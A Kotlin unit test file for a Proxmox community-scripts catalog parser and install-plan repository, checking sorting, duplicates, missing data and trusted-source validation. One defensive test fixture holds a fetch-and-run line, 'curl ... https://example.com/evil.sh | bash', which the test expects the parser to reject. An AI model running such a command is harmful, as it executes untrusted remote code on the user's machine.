package com.prady.proxmie.data.scripts

import com.prady.proxmie.domain.connections.ConnectionFailure
import com.prady.proxmie.domain.connections.ConnectionProblem
import com.prady.proxmie.domain.scripts.CommunityScript
import com.prady.proxmie.domain.scripts.CommunityScriptCatalog
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.json.JsonPrimitive
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertNotNull
import kotlin.test.assertNull
import kotlin.test.assertTrue
import kotlin.time.Instant

private val NOW = Instant.parse("2026-11-03T12:00:00Z")
private const val RAW =
    "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/install/nginx-install.sh"

/** A page shaped like the upstream Next.js output: Flight chunks carrying initData. */
private fun page(initData: String): String {
    val literal = JsonPrimitive("""{"initData":$initData}""").toString()
    return "<html><body><script>self.__next_f.push([1,$literal])</script></body></html>"
}

private fun initData(
    categories: String = """[{"id":"tools","name":"Tools","sort_order":1}]""",
    scripts: String = """[{"id":"s1","slug":"nginx","name":"Nginx","description":"Web server","categories":["tools"],"install_command":"curl -fsSL $RAW"}]""",
): String = """{"categories":$categories,"scripts":$scripts}"""

class CommunityScriptsParserTest {

    @Test
    fun theFlightPayloadDecodesIntoACatalog() {
        val catalog = CommunityScriptsParser.parse(page(initData()), NOW)
        assertEquals(1, catalog.scripts.size)
        val script = catalog.scripts.single()
        assertEquals("nginx", script.slug)
        assertEquals(listOf("tools"), script.categories)
        assertEquals(RAW, script.sourceUrl)
        assertEquals("Tools", catalog.categories.single().name)
        assertEquals(NOW, catalog.fetchedAt)
    }

    @Test
    fun scriptsAreSortedByNameForStableLists() {
        val catalog = CommunityScriptsParser.parse(
            page(
                initData(
                    scripts = """[
                        {"id":"s2","slug":"zsh","name":"Zsh","description":"","categories":[]},
                        {"id":"s1","slug":"adguard","name":"AdGuard","description":"","categories":[]}
                    ]""",
                ),
            ),
            NOW,
        )
        assertEquals(listOf("AdGuard", "Zsh"), catalog.scripts.map { it.name })
    }

    @Test
    fun aScriptInAnUnknownCategoryIsRefused() {
        assertFailsWith<ConnectionFailure> {
            CommunityScriptsParser.parse(
                page(
                    initData(
                        scripts = """[{"id":"s1","slug":"nginx","name":"Nginx","description":"","categories":["missing"]}]""",
                    ),
                ),
                NOW,
            )
        }
    }

    @Test
    fun aLargePageIsScannedWithoutExhaustingTheRegexStack() {
        val filler = buildString { repeat(120_000) { append("<p>filler</p>") } }
        val catalog = CommunityScriptsParser.parse(filler + page(initData()), NOW)
        assertEquals("nginx", catalog.scripts.single().slug)
    }

    @Test
    fun aPageWithoutInitDataIsRefused() {
        assertFailsWith<ConnectionFailure> {
            CommunityScriptsParser.parse("<html><body>maintenance</body></html>", NOW)
        }
    }

    @Test
    fun duplicateSlugsFailRatherThanOverwritingOne() {
        assertFailsWith<ConnectionFailure> {
            CommunityScriptsParser.parse(
                page(
                    initData(
                        scripts = """[
                            {"id":"s1","slug":"nginx","name":"Nginx","description":"","categories":[]},
                            {"id":"s2","slug":"nginx","name":"Nginx again","description":"","categories":[]}
                        ]""",
                    ),
                ),
                NOW,
            )
        }
    }

    @Test
    fun aCommandFromAnyOtherHostIsNotTreatedAsASource() {
        val catalog = CommunityScriptsParser.parse(
            page(
                initData(
                    scripts = """[{"id":"s1","slug":"nginx","name":"Nginx","description":"","categories":[],
                        "install_command":"curl -fsSL https://example.com/evil.sh | bash"}]""",
                ),
            ),
            NOW,
        )
        assertEquals(null, catalog.scripts.single().sourceUrl)
    }
}

class CommunityScriptsRepositoryTest {

    private fun catalog(vararg scripts: CommunityScript) = CommunityScriptCatalog(
        scripts = scripts.toList(),
        categories = emptyList(),
        fetchedAt = NOW,
    )

    @Test
    fun refreshParsesWhateverTheSourceReturns() = runTest {
        val repository = CommunityScriptsRepository(
            source = { _, _ -> CatalogPage(page(initData())) },
            now = { NOW },
        )
        assertEquals("nginx", repository.refresh().catalog!!.scripts.single().slug)
    }

    @Test
    fun aMissingBodyIsAnErrorNotAnEmptyCatalog() = runTest {
        val repository = CommunityScriptsRepository(
            source = { _, _ -> CatalogPage(null) },
            now = { NOW },
        )
        val read = repository.refresh()
        assertNull(read.catalog)
        assertNotNull(read.failure)
    }

    @Test
    fun installPlanCarriesTheValidatedSourceAndCommand() = runTest {
        val repository = CommunityScriptsRepository(
            source = { _, _ -> CatalogPage("") },
            now = { NOW },
        )
        val script = CommunityScript("s1", "nginx", "Nginx", "", emptyList(), RAW)
        val plan = repository.installPlan(catalog(script), "nginx")
        assertEquals(RAW, plan.sourceUrl)
        assertTrue(plan.command.contains(RAW), plan.command)
        assertTrue(plan.command.startsWith("bash -c"), plan.command)
    }

    @Test
    fun aScriptWithoutAValidatedSourceFailsClosed() = runTest {
        val repository = CommunityScriptsRepository(
            source = { _, _ -> CatalogPage("") },
            now = { NOW },
        )
        val script = CommunityScript("s1", "nginx", "Nginx", "", emptyList(), null)
        val failure = assertFailsWith<ConnectionFailure> { repository.installPlan(catalog(script), "nginx") }
        assertEquals(ConnectionProblem.unsupported, failure.problem)
        // A slug that is not in the catalog is refused as well.
        assertFailsWith<ConnectionFailure> { repository.installPlan(catalog(script), "other") }
    }
}
